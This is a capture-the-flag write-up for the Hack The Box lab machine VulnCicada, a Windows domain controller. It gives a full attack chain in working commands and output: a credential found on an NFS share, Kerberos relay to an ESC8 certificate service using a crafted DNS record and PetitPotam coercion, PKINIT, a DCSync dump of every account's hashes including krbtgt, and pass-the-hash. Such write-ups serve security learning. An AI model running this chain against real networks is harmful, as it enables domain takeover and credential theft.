# VulnCicada — Hack The Box Writeup

| Property       | Value                                                                                                                    |
| -------------- | ------------------------------------------------------------------------------------------------------------------------ |
| **Machine**    | VulnCicada                                                                                                               |
| **OS**         | Windows Server (Domain Controller — DC-JPQ225.cicada.vl)                                                                  |
| **IP**         | 10.129.234.48                                                                                                            |
| **Domain**     | cicada.vl / dc-jpq225.cicada.vl                                                                                          |
| **Difficulty** | Medium                                                                                                                   |
| **Author**     | PeterTheFlower / Pitiliti1                                                                                               |
| **Tags**       | Active Directory, NFS Share, Sticky-Note Credential Leak, NTLM Disabled (Kerberos-only), BloodHound, ADCS ESC8, Kerberos Relay, CTI DNS Record, PetitPotam Coercion, Certipy Relay, PKINIT, DCSync |

---

## Summary

VulnCicada is a Medium Windows machine that is, quite literally, a **Domain Controller** (`DC-JPQ225.cicada.vl`). It's a nice change of pace: everything screams "AD" right from the nmap — DNS, Kerberos, LDAP, SMB, Global Catalog — and the usual NTLM-based tricks are all shut off because **NTLM is disabled** on this box. Only Kerberos authentication works, which forces a different mindset for every step.

The entry point isn't AD itself, though — it's an **NFS export** (`/profiles`, world-readable). Mounting it drops us into a share full of users'  directories, and one of them (`Rosie.Powell`) has a `marketing.png` we can't read because of NFS permissions. We fix the file permissions locally on our mount and the image turns out to contain a **sticky note with Rosie's password** — `Rosie.Powell : Cicada123`. From there we get a Kerberos TGT, run BloodHound (no roastables), and Certipy flags the CA with **ESC8** (web enrollment enabled over HTTP).

The problem: NTLM is disabled, so the classic ESC8 NTLM relay is dead. The workaround is the **Kerberos Relay** flavor of ESC8: we add a crafty DNS record whose name carries a serialized CTI blob (so the coerced DC computes a valid SPN for *its own* machine account but connects to *us*), run `certipy relay`, and coerce the DC via **PetitPotam** (`coerce_plus`). The relayed Kerberos auth gets us a certificate for `DC-JPQ225$`, which via **PKINIT** gives us the DC machine account's TGT and NT hash. With DC$ in hand, **DCSync** dumps the whole domain — including `Administrator` — and we `evil-winrm` our way to both flags.

---

## 1. Reconnaissance

### 1.1 Port Scan

```bash
nmap -p- -Pn -v -sV -sC -T4 -oN nmap.txt 10.129.234.48
```

```
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
| http-methods:
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
|_http-title: IIS Windows Server
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-07 16:16:13Z)
111/tcp   open  rpcbind       2-4 (RPC #100000)
| rpcinfo:
|   100003  2,3         2049/udp   nfs
|   100003  3           2049/tcp   nfs
|   100005  1,2,3       2049/tcp   mountd
|   100021  1,2,3,4     2049/tcp   nlockmgr
|   100024  1           2049/tcp   status
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: cicada.vl, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC-JPQ225.cicada.vl
| Issuer: commonName=cicada-DC-JPQ225-CA
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: cicada.vl, Site: Default-First-Site-Name)
2049/tcp  open  nlockmgr      1-4 (RPC #100021)
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: cicada.vl, Site: Default-First-Site-Name)
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: cicada.vl, Site: Default-First-Site-Name)
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
50162/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
50165/tcp open  msrpc         Microsoft Windows RPC
50182/tcp open  msrpc         Microsoft Windows RPC
50243/tcp open  msrpc         Microsoft Windows RPC
50706/tcp open  msrpc         Microsoft Windows RPC
50957/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC-JPQ225; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled and required
```

| Port     | State | Service       | Version / Notes                          |
|:---------|:------|:--------------|:-----------------------------------------|
| 53/tcp   | open  | DNS           | Simple DNS Plus                          |
| 80/tcp   | open  | HTTP          | Microsoft IIS httpd 10.0                 |
| 88/tcp   | open  | Kerberos      | Microsoft Windows Kerberos               |
| 111/tcp  | open  | rpcbind       | —                                        |
| 135/tcp  | open  | MSRPC         | Microsoft Windows RPC                    |
| 139/tcp  | open  | NetBIOS       | Microsoft Windows netbios-ssn            |
| 389/tcp  | open  | LDAP          | Active Directory LDAP (cicada.vl)        |
| 445/tcp  | open  | SMB           | Microsoft-ds (signing required)          |
| 464/tcp  | open  | kpasswd5      | —                                        |
| 593/tcp  | open  | RPC over HTTP | —                                        |
| 636/tcp  | open  | LDAPS         | —                                        |
| 2049/tcp | open  | NFS           | nlockmgr / mountd / nfs                  |
| 3268/tcp | open  | GC            | Global Catalog LDAP                      |
| 3269/tcp | open  | GC/SSL        | Global Catalog LDAPS                     |
| 3389/tcp | open  | RDP           | Microsoft Terminal Services              |
| 9389/tcp | open  | ADWS          | .NET Message Framing                     |

> **Theory — Port Combination Analysis:**
> This is a textbook **Domain Controller** footprint: `53` (DNS) + `88` (Kerberos) + `389/636` (LDAP/LDAPS) + `3268/3269` (Global Catalog) + `9389` (AD Web Services) is the unmistakable AD DC combo. The two extra things that stand out for an attack surface:
> - **`2049 NFS`** — an NFS export on a Windows box is unusual and worth checking immediately; it's often a sloppy "share the profiles" shortcut.
> - **`80 IIS`** — and look at the LDAP certificate issuer: **`cicada-DC-JPQ225-CA`**. There's an internal **Certificate Authority** here. AD CS + a web server is a strong smell of **ESC8**.
>
> The SMB signing is required and, as we'll see, NTLM itself is disabled — so I should keep Kerberos in mind for everything. The `smb2` block also confirms `Host: DC-JPQ225`.

### 1.2 Web Enumeration — HTTP 80

```bash
curl -I http://10.129.234.48:80
```

```
HTTP/1.1 200 OK
Content-Length: 703
Content-Type: text/html
Last-Modified: Fri, 13 Sep 2024 15:17:21 GMT
Accept-Ranges: bytes
ETag: "fdd9857f05db1:0"
Server: Microsoft-IIS/10.0
Date: Mon, 07 Dec 2026 16:16:42 GMT
```

Nothing but the **default IIS page**:

![IIS default page](images_writeup/iis_default_page.png)

> **Theory — Dead End, But Note the Server:**
> The default IIS landing page means there's no interesting site on port 80 *by hostname*. But given the CA is installed, it's worth remembering that IIS is present — the AD CS **web enrollment** endpoint (`/certsrv/`) usually lives on that same IIS. That's a breadcrumb we'll only fully appreciate once Certipy tells us ESC8 is possible.

### 1.3 DNS — 53

First attempt at a zone transfer failed, so I queried `ANY` to get the zone info:

```bash
dig axfr @10.129.234.48 cicada.vl
; Transfer failed.
```

```bash
dig any @10.129.234.48 cicada.vl
```

```
;; ANSWER SECTION:
cicada.vl.		600	IN	A	10.129.234.48
cicada.vl.		3600	IN	NS	dc-jpq225.cicada.vl.
cicada.vl.		3600	IN	SOA	dc-jpq225.cicada.vl. hostmaster.cicada.vl. 219 900 600 86400 3600
cicada.vl.		600	IN	AAAA	dead:beef::af2e:e273:75c6:d87e
cicada.vl.		600	IN	AAAA	dead:beef::4703:fe51:d7da:ccaf
cicada.vl.		600	IN	AAAA	dead:beef::245

;; ADDITIONAL SECTION:
dc-jpq225.cicada.vl.	3600	IN	A	10.129.234.48
dc-jpq225.cicada.vl.	3600	IN	AAAA	dead:beef::af2e:e273:75c6:d87e
```

The AXFR didn't work, but `ANY` gives us the essentials: the domain is **`cicada.vl`** and the DC is **`dc-jpq225.cicada.vl`**, both resolving to `10.129.234.48`. Both of these go into `/etc/hosts`.

> **Theory — Why add hostnames early:**
> So much of AD tooling (Kerberos SPNs, Certipy, BloodHound, evil-winrm) cares about the *hostname* rather than the bare IP, and Kerberos tickets are tied to the SPN. Getting `cicada.vl` and `dc-jpq225.cicada.vl` into `/etc/hosts` up front avoids a whole class of "why doesn't the ticket work" headaches later.

```bash
echo "10.129.234.48 cicada.vl dc-jpq225.cicada.vl DC-JPQ225" | sudo tee -a /etc/hosts
```

### 1.4 SMB — 445

```bash
smbclient -N -L //10.129.234.48
session setup failed: NT_STATUS_NOT_SUPPORTED
```

Null session fails. Let's register the domain and see what the box tells us:

```bash
nxc smb 10.129.234.48 --shares
```

```
SMB   10.129.234.48   445   DC-JPQ225   [*]  x64 (name:DC-JPQ225) (domain:cicada.vl) (signing:True) (SMBv1:False) (NTLM:False) (DC:True)
SMB   10.129.234.48   445   DC-JPQ225   [-] Error enumerating shares: STATUS_USER_SESSION_DELETED
```

Notice the giveaway: **`(NTLM:False)`**. NTLM authentication is disabled on this DC. Let's try the Guest account just to be thorough:

```bash
nxc smb 10.129.234.48 -u Guest -p '' --shares
```

```
SMB   10.129.234.48   445   DC-JPQ225   [*]  x64 (name:DC-JPQ225) (domain:cicada.vl) (signing:True) (SMBv1:False) (NTLM:False) (DC:True)
SMB   10.129.234.48   445   DC-JPQ225   [-] cicada.vl\Guest: STATUS_NOT_SUPPORTED
```

> **Theory — `NTLM:False` changes everything:**
> `(NTLM:False)` means only **Kerberos** is accepted. That rules out a big chunk of the usual AD playbook: no NTLM relay via SMB, no simple null/guest auth, no pass-the-hash for *initial* auth. From here on every tool has to speak Kerberos — `getTGT`, `-k`, ccaches, etc. Keep this in the back of your head, because it's exactly the constraint that makes the ESC8 step interesting later.

User enumeration over Kerberos (which doesn't need credentials) is fair game though:

```bash
kerbrute userenum -d cicada.vl --dc 10.129.234.48 /usr/share/seclists/Usernames/top-usernames-shortlist.txt -o valid.txt
```

```
[*] VALID USERNAME:	 administrator@cicada.vl
[*] Done! Tested 17 usernames (1 valid) in 0.126 seconds
```

Only the built-in `administrator` shows up — nothing actionable. **Only Kerberos auth, no easy way in from this side.**

### 1.5 NFS — 2049

This is the one that looks out of place. Let's list exports:

```bash
showmount -e 10.129.234.48
```

```
Export list for 10.129.234.48:
/profiles (everyone)
```

`/profiles` exported to **everyone** — that's our way in. Mount it:

```bash
sudo mkdir -p /mnt/nfs
sudo mount -t nfs 10.129.234.48:/profiles /mnt/nfs -o vers=3,nolock
```

```bash
ls /mnt/nfs
```

```
Administrator    Debra.Wright    Jordan.Francis  Katie.Ward      Richard.Gibbons  Shirley.West
Daniel.Marshall  Jane.Carter     Joyce.Andrews   Megan.Simpson   Rosie.Powell
```

A dump of every user's profile directory. Most are empty, but **Rosie's** has something in it — except we can't read it because the file is owned elsewhere and we're just the anonymous NFS client:

> **Theory — NFS ownership "bug":**
> When mounting NFS on Linux, the local kernel maps the remote UIDs to *local* UIDs. If a file is owned by a UID that doesn't exist locally, we get `nobody`-style ownership and can't read it even though the export is "everyone". The fix is almost trivial: **chown the file to our own user** on the mounted copy (we control the client-side mapping), then read it. This is the classic NFS misconfiguration footgun — the export permissions are loose, but the *file* permissions get in the way, and we simply override them on our side.

```bash
sudo chown kalipiotr:kalipiotr /mnt/nfs/Rosie.Powell/marketing.png
chmod 644 /mnt/nfs/Rosie.Powell/marketing.png
```

```bash
ls -la /mnt/nfs/Rosie.Powell/marketing.png
```

```
-rw-r--r-- 1 kalipiotr kalipiotr 1832505 Sep 13  2024 /mnt/nfs/Rosie.Powell/marketing.png
```

```bash
file /mnt/nfs/Rosie.Powell/marketing.png
```

```
/mnt/nfs/Rosie.Powell/marketing.png: PNG image data, 1024 x 1024, 8-bit/color RGB, non-interlaced
```

Opening the image, there's a **sticky note** stuck in it with a password:

![Rosie's sticky note with password](images_writeup/rosie_sticky_note.png)

**Recovered credentials:** `Rosie.Powell : Cicada123`

---

## 2. Initial Access — Kerberos, BloodHound, and Spotting ESC8

### 2.1 Validating the Credentials (Kerberos)

Because NTLM is disabled, we authenticate with `-k` (Kerberos):

```bash
nxc smb 10.129.234.48 -u 'Rosie.Powell' -p 'Cicada123' -k
```

```
SMB   10.129.234.48   445   DC-JPQ225   [*]  x64 (name:DC-JPQ225) (domain:cicada.vl) (signing:True) (SMBv1:False) (NTLM:False) (DC:True)
SMB   10.129.234.48   445   DC-JPQ225   [+] cicada.vl\Rosie.Powell:Cicada123
```

Valid. Now enumerate shares:

```bash
nxc smb 10.129.234.48 -u 'Rosie.Powell' -p 'Cicada123' --shares -k
```

```
Share           Permissions    Remark
-----           -----------    ------
ADMIN$                         Remote Admin
C$                             Default share
CertEnroll      READ           Active Directory Certificate Services share
IPC$            READ           Remote IPC
NETLOGON        READ           Logon server share
profiles$       READ,WRITE
SYSVOL          READ           Logon server share
```

> **Theory — `CertEnroll`:**
> The `CertEnroll` share is the AD CS "public" share where the CA publishes its certificate and CRL. Its mere presence confirms AD CS is installed. Worth remembering when we get to ESC8.

### 2.2 BloodHound

Let's map the domain. BloodHound over Kerberos:

```bash
bloodhound-python -u 'rosie.powell' -p 'Cicada123' -ns 10.129.234.48 -d cicada.vl -c all -k
```

Result: **no kerberoastable users, no AS-REP roastable users.** Rosie isn't an obvious ACL-abuse path either. So the "easy wins" (roasting) are off the table, and combined with NTLM being disabled, this is shaping up to be a **misconfiguration** / **AD CS** box rather than a credential-abuse box.

### 2.3 Getting a TGT

For all the Kerberos tooling we'll need a ticket cache:

```bash
impacket-getTGT cicada.vl/rosie.powell:Cicada123 -dc-ip 10.129.234.48
```

```bash
export KRB5CCNAME=$PWD/rosie.powell.ccache
```

```bash
klist
```

```
Ticket cache: FILE:/home/kalipiotr/Desktop/HTB/machines/vulncicada/rosie.powell.ccache
Default principal: rosie.powell@CICADA.VL

Valid starting       Expires              Service principal
12/07/2026 17:51:07  12/08/2026 03:51:07  krbtgt/CICADA.VL@CICADA.VL
	renew until 12/08/2026 17:51:07
```

### 2.4 Certipy `find` — ESC8

Now the AD CS check — the main event of this box:

```bash
certipy-ad find -u 'rosie.powell@cicada.vl' -k -no-pass -dc-ip 10.129.234.48 -target dc-jpq225.cicada.vl -vulnerable
```

```
[*] Found 33 certificate templates
[*] Found 1 certificate authority
[*] Found 11 enabled certificate templates
[*] Retrieving CA configuration for 'cicada-DC-JPQ225-CA' via RRP
[*] Successfully retrieved CA configuration for 'cicada-DC-JPQ225-CA'
[*] Checking web enrollment for CA 'cicada-DC-JPQ225-CA' @ 'DC-JPQ225.cicada.vl'
[!] Error checking web enrollment: timed out
```

The web-enrollment check timed out (that's just my connectivity/time quirk, the data still got saved). Reading the saved report:

```bash
cat 20261207175226_Certipy.txt
```

```
Certificate Authorities
  0
    CA Name                             : cicada-DC-JPQ225-CA
    DNS Name                            : DC-JPQ225.cicada.vl
    Certificate Subject                 : CN=cicada-DC-JPQ225-CA, DC=cicada, DC=vl
    ...
    Web Enrollment
      HTTP
        Enabled                         : True
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    ...
    Permissions
      Enroll                            : CICADA.VL\Authenticated Users
    [!] Vulnerabilities
      ESC8                              : Web Enrollment is enabled over HTTP.
Certificate Templates                   : [!] Could not find any certificate templates
```

> **Theory — What ESC8 actually is:**
> **ESC8** is the AD CS attack where the CA exposes **web enrollment** (`/certsrv/`) and that endpoint accepts authentication without enforcing **Extended Protection for Authentication (EPA)**. Web enrollment is an HTTP(S) interface — and HTTP auth is relay-friendly. The classic ESC8 play: coerce a victim (often the DC itself) into authenticating to *you* (via SMB), then **relay that authentication** to the CA's web enrollment and request a certificate in the victim's name. If you coerce the DC's machine account, you get a certificate for `DC-JPQ225$` — and a certificate for the DC machine account is essentially domain admin (PKINIT → TGT → DCSync).
>
> Normally the relay is **NTLM**: you catch the victim's NTLM challenge/response over SMB and forward it to `/certsrv/certfnsh.asp`. But here's our problem — **`(NTLM:False)`**. The DC won't do NTLM, so the classic NTLM relay has nothing to catch. That's why this box is special.

This exact "NTLM disabled but ESC8 present" trap is a known scenario. I had a bit of trouble because *only Kerberos* is enabled, so I leaned on this reference for the Kerberos-relay variant:
<https://raw.githubusercontent.com/transilienceai/communitytools/refs/heads/main/skills/system/reference/scenarios/ad/adcs-esc8-kerb-relay.md>

> **Theory — Kerberos Relay ESC8 (the whole idea in one place):**
>
> Since NTLM is dead, we relay **Kerberos** instead. The magic is a trick with **DNS**: when you add an **A record** for a hostname of the form
>
> ```
> <DC_NETBIOS> + <serialized empty CREDENTIAL_TARGET_INFORMATION (CTI) blob>
> ```
>
> e.g. `DC-JPQ225` + `1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA`, the victim DC will resolve that name, parse the CTI blob and conclude the target SPN is **its own machine account** (`cifs/DC-JPQ225$`) — but it opens the TCP/445 socket to whatever IP the **A record** points at, which is **us**. So the DC sends us a Kerberos **AP-REQ** that is valid for its *own* SMB service.
>
> We then relay that AP-REQ to the DC's **HTTP web-enrollment** endpoint (`/certsrv/certfnsh.asp`). Would it fail because "cifs" ≠ "http"? That's the crux — the cross-protocol SPN mismatch is exactly what's exploitable here (EPA / channel binding is what would normally stop this, and it isn't enforced). The CA accepts the relayed authentication and, because we ask for the **`DomainController`** template, issues a certificate for `DC-JPQ225$`.
>
> From the certificate we do **PKINIT** (`certipy auth -pfx`): prove we hold the key of `DC-JPQ225$`, obtain a **TGT** for the DC machine account, and — because machine accounts have a recoverable secret — dump its **NT hash**. With the DC's machine account we can **DCSync** the whole domain.

So the plan is clear:
1. Add the special CTI DNS record pointing at our IP.
2. Start `certipy relay` listening on `:445`, relaying to the web enrollment.
3. Coerce the DC into authenticating (PetitPotam / `coerce_plus`).
4. Get a `DC-JPQ225.pfx` certificate.
5. PKINIT → DC$ TGT + NT hash.
6. DCSync.

---

## 3. Exploitation — Kerberos Relay to ESC8

### 3.1 Adding the CTI DNS Record

We need write access to DNS — normal authenticated users have **create-child** on `MicrosoftDNS` in AD, so `bloodyad` over Kerberos does it:

```bash
bloodyad --host DC-JPQ225.cicada.vl --dc-ip 10.129.234.48 -d cicada.vl -k --kerberos add dnsRecord "DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA" 10.10.15.197
```

```
[+] Adding "DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA" to "DC=cicada.vl,CN=MicrosoftDNS,DC=DomainDnsZones,DC=cicada,DC=vl"
[+] DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA has been successfully added
```

> **Theory — Why this exact name:**
> The prefix **`DC-JPQ225`** is the DC's NetBIOS name, and the trailing `1UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA` is the base64 of an empty serialized CTI blob. The victim's DNS/SSP parses that blob, resolves the SPN against its *own* NetBIOS (so the SPN is `host/DC-JPQ225$`, valid for the box itself), then connects to the A record's IP — `10.10.15.197`, my `tun0`. That mismatch (correct SPN, wrong IP) is what makes the victim hand us a ticket it believes is going to itself.
>
> One gotcha: DNS records added over LDAP can take a DNS-reload cycle (~3–5 min) to propagate on the DC's own resolver, so verify before coercing.

Verify the record resolves to us:

```bash
dig +short @10.129.234.48 DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA.cicada.vl
```

```
10.10.15.197
```

Good — the DC's resolver now resolves our special name to the attacker IP.

### 3.2 Starting the Relay

`certipy relay` listens on **TCP/445** (we're impersonating an SMB service to catch the DC's AP-REQ) and forwards the authentication to the CA's web enrollment:

```bash
sudo certipy-ad relay -target 'http://DC-JPQ225.cicada.vl/' -template DomainController -ca cicada-DC-JPQ225-CA -interface 10.10.15.197
```

```
[*] Targeting http://DC-JPQ225.cicada.vl/certsrv/certfnsh.asp (ESC8)
[*] Listening on 10.10.15.197:445
[*] Setting up SMB Server on port 445
```

> **Theory — Two things to notice:**
> - `-target` is the **HTTP** web-enrollment URL, and Certipy already recognizes it as ESC8 (`/certsrv/certfnsh.asp`).
> - `-template DomainController` is what yields a certificate usable for `DC-JPQ225$`. If we didn't ask for the DC template we'd just get a cert for the coerced *principal* and it might not be the machine account.
> - Binding `:445` requires **root** (privileged port) — hence `sudo`.

### 3.3 Coercing the DC (PetitPotam via `coerce_plus`)

With the relay listening, we force the DC's machine account to authenticate to our special DNS name. `coerce_plus` walks all the MS-EFSRPC opnums and reaches `EfsRpcAddUsersToFile`, which a **low-priv authenticated user** can still trigger (the classic `EfsRpcOpenFileRaw` is admin-only):

```bash
nxc smb DC-JPQ225.cicada.vl -u Rosie.Powell -p 'Cicada123' -k -M coerce_plus -o LISTENER="DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA" METHOD=PetitPotam
```

```
SMB          DC-JPQ225.cicada.vl 445   DC-JPQ225   [*]  x64 (name:DC-JPQ225) (domain:cicada.vl) (signing:True) (SMBv1:False) (NTLM:False) (DC:True)
SMB          DC-JPQ225.cicada.vl 445   DC-JPQ225   [+] cicada.vl\Rosie.Powell:Cicada123
COERCE_PLUS  DC-JPQ225.cicada.vl 445   DC-JPQ225   VULNERABLE, PetitPotam
COERCE_PLUS  DC-JPQ225.cicada.vl 445   DC-JPQ225   Exploit Success, efsrpc\EfsRpcAddUsersToFile
```

> **Theory — What just happened:**
> The coerced DC connected to `\\DC-JPQ2251UWh...YBAAAA` (our special name). It parsed the CTI blob, built a valid `cifs/DC-JPQ225$` AP-REQ, and because the A record points at us, that AP-REQ landed on our `certipy relay` listener. The relay then forwarded it to the CA's web enrollment over HTTP, which issued us a certificate for `DC-JPQ225$`. `certipy` drops it as **`dc-jpq225.pfx`**.

### 3.4 PKINIT — Certificate to DC$ TGT and NT Hash

Now we use the certificate. `certipy auth -pfx` does PKINIT to obtain a TGT for the DC machine account and then unwraps its NT hash:

```bash
certipy-ad auth -pfx dc-jpq225.pfx -dc-ip 10.129.234.48
```

```
[*] Certificate identities:
[*]     SAN DNS Host Name: 'DC-JPQ225.cicada.vl'
[*]     Security Extension SID: 'S-1-5-21-687703393-1447795882-66098247-1000'
[*] Using principal: 'dc-jpq225$@cicada.vl'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'dc-jpq225.ccache'
[*] Wrote credential cache to 'dc-jpq225.ccache'
[*] Trying to retrieve NT hash for 'dc-jpq225$'
[*] Got hash for 'dc-jpq225$@cicada.vl': aad3b435b51404eeaad3b435b51404ee:a65952c664e9cf5de60195626edbeee3
```

> **Theory — PKINIT:**
> PKINIT lets you authenticate with a **certificate** instead of a password — you prove possession of the private key, and the KDC issues you a TGT. `certipy` uses the `DC-JPQ225$` certificate to get a TGT, and since it can also read the machine account's password material, it hands us the **NT hash**: `a65952c664e9cf5de60195626edbeee3`. We're now effectively the Domain Controller itself.

### 3.5 A TGT from the DC$ Hash

Just to have a clean ccache from the hash (and to confirm the hash works on its own):

```bash
impacket-getTGT -hashes :a65952c664e9cf5de60195626edbeee3 'cicada.vl/DC-JPQ225$' -dc-ip 10.129.234.48
```

```
[*] Saving ticket in DC-JPQ225$.ccache
```

```bash
export KRB5CCNAME=DC-JPQ225\$.ccache
```

---

## 4. Domain Compromise — DCSync

With the **DC machine account**, we can ask the DC to replicate its own directory data (DCSync — machine accounts have replication rights by virtue of being the DC, and `DRSUAPI` lets us pull secrets):

```bash
impacket-secretsdump -k -no-pass -just-dc 'cicada.vl/DC-JPQ225$@DC-JPQ225.cicada.vl'
```

```
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:85a0da53871a9d56b6cd05deda3a5e87:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:8dd165a43fcb66d6a0e2924bb67e040c:::
cicada.vl\Shirley.West:1104:aad3b435b51404eeaad3b435b51404ee:ff99630bed1e3bfd90e6a193d603113f:::
cicada.vl\Jordan.Francis:1105:aad3b435b51404eeaad3b435b51404ee:f5caf661b715c4e1435dfae92c2a65e3:::
cicada.vl\Jane.Carter:1106:aad3b435b51404eeaad3b435b51404ee:7e133f348892d577014787cbc0206aba:::
cicada.vl\Joyce.Andrews:1107:aad3b435b51404eeaad3b435b51404ee:584c796cd820a48be7d8498bc56b4237:::
cicada.vl\Daniel.Marshall:1108:aad3b435b51404eeaad3b435b51404ee:8cdf5eeb0d101559fa4bf00923cdef81:::
cicada.vl\Rosie.Powell:1109:aad3b435b51404eeaad3b435b51404ee:ff99630bed1e3bfd90e6a193d603113f:::
cicada.vl\Megan.Simpson:1110:aad3b435b51404eeaad3b435b51404ee:6e63f30a8852d044debf94d73877076a:::
cicada.vl\Katie.Ward:1111:aad3b435b51404eeaad3b435b51404ee:42f8890ec1d9b9c76a187eada81adf1e:::
cicada.vl\Richard.Gibbons:1112:aad3b435b51404eeaad3b435b51404ee:d278a9baf249d01b9437f0374bf2e32e:::
cicada.vl\Debra.Wright:1113:aad3b435b51404eeaad3b435b51404ee:d9a2147edbface1666532c9b3acafaf3:::
DC-JPQ225$:1000:aad3b435b51404eeaad3b435b51404ee:a65952c664e9cf5de60195626edbeee3:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:f9181ec2240a0d172816f3b5a185b6e3e0ba773eae2c93a581d9415347153e1a
Administrator:aes128-cts-hmac-sha1-96:926e5da4d5cd0be6e1cea21769bb35a4
krbtgt:aes256-cts-hmac-sha1-96:ed5b82d607535668e59aa8deb651be5abb9f1da0d31fa81fd24f9890ac84693d
...
```

> **Theory — DCSync:**
> `secretsdump` with `-just-dc` uses the **DRSUAPI** (Directory Replication Service) protocol — the same mechanism DCs use to replicate with each other. Since `DC-JPQ225$` *is* a DC, it has the replication rights (`DS-Replication-Get-Changes` etc.) and will happily hand out every account's hashes and Kerberos keys. That's game over for the domain: we have `Administrator`'s NTLM hash and the `krbtgt` key (which would equal a Golden Ticket). The `DC-JPQ225$` hash we see here matches the one we got via PKINIT, confirming the chain.

### 4.1 Foothold as Administrator (Pass-the-Hash → TGT)

Get a TGT for `Administrator` from the dumped hash:

```bash
impacket-getTGT -hashes :85a0da53871a9d56b6cd05deda3a5e87 'cicada.vl/Administrator' -dc-ip 10.129.234.48
```

```
[*] Saving ticket in Administrator.ccache
```

```bash
export KRB5CCNAME=Administrator.ccache
```

Then log in via WinRM over Kerberos:

```bash
evil-winrm -i DC-JPQ225.cicada.vl -r cicada.vl
```

### 4.2 User & Root Flags

```powershell
type user.txt
```

```
fb0f3d29505351a4cd32ba9418a4fb95
```

**🚩 User flag obtained.**

```powershell
type C:\Users\Administrator\Desktop\root.txt
```

```
e13e9491ca987ffe76d06832ce24645a
```

**🚩 Root flag obtained: `e13e9491ca987ffe76d06832ce24645a`**

---

## 5. Attack Path Summary

```
         ┌──────────────────────────────┐
         │   Nmap — DC footprint        │
         │   53/88/389/445/2049/3268    │
         │   (NTLM:False, DC:True)      │
         └──────────────┬───────────────┘
                        │
         ┌──────────────▼───────────────┐
         │   DNS ANY → cicada.vl        │
         │   dc-jpq225.cicada.vl        │
         │   + /etc/hosts               │
         └──────────────┬───────────────┘
                        │
         ┌──────────────▼───────────────┐
         │   NFS /profiles (everyone)   │
         │   chown marketing.png        │
         │   sticky note → Cicada123    │
         │   Rosie.Powell:Cicada123     │
         └──────────────┬───────────────┘
                        │  getTGT (-k), BloodHound
                        │  (no roastables)
                        ▼
         ┌──────────────────────────────┐
         │   Certipy find -vulnerable   │
         │   ESC8: web enrollment HTTP  │
         │   ...but NTLM disabled!      │
         └──────────────┬───────────────┘
                        │  Kerberos Relay variant
                        │  1) bloodyad add CTI DNS → attacker
                        │  2) certipy relay :445 → /certsrv
                        │  3) coerce_plus PetitPotam
                        ▼
         ┌──────────────────────────────┐
         │   dc-jpq225.pfx (DC$)        │
         │   certipy auth → PKINIT      │
         │   → DC$ TGT + NT hash        │
         └──────────────┬───────────────┘
                        │  secretsdump -just-dc (DRSUAPI)
                        ▼
         ┌──────────────────────────────┐
         │   DCSync → Admin + krbtgt    │
         │   getTGT -hashes Admin       │
         │   evil-winrm (-r cicada.vl)  │
         │   ► 🚩 user.txt + root.txt   │
         └──────────────────────────────┘
```

---

## 6. Tools Used

| Tool                  | Purpose                                                              |
|:----------------------|:---------------------------------------------------------------------|
| **Nmap**              | Full TCP port scan, DC service fingerprint                           |
| **dig**               | DNS `ANY` query / confirming the malicious CTI record resolves to us |
| **NetExec (`nxc`)**   | SMB shares enumeration + `coerce_plus` PetitPotam coercion           |
| **kerbrute**          | Kerberos username enumeration (only `administrator`)                 |
| **showmount / mount** | Enumerating and mounting the world-readable `/profiles` NFS export   |
| **BloodHound**        | Domain mapping (no roastable / ACL-abuse path)                       |
| **Impacket `getTGT`** | Requesting Kerberos TGTs (Rosie, DC$, Administrator)                 |
| **Certipy**           | `find` (ESC8 discovery), `relay` (Kerberos relay), `auth` (PKINIT)   |
| **bloodyAD**          | Adding the CTI DNS A record over Kerberos                            |
| **PetitPotam**        | (via `coerce_plus`) coercing the DC's machine account auth           |
| **Impacket `secretsdump`** | DCSync via DRSUAPI with the DC machine account                  |
| **evil-winrm**        | Kerberos-authenticated WinRM shell as `Administrator`                |

---

## 7. Lessons Learned

1. **An NFS export on a Windows DC is a goldmine** — `/profiles` exported to `everyone` handed us a user's profile directory, and a client-side `chown` bypassed the file permission roadblock. NFS on Windows is rare and almost always misconfigured; it belongs near the top of the enumeration list when port 2049 shows up.

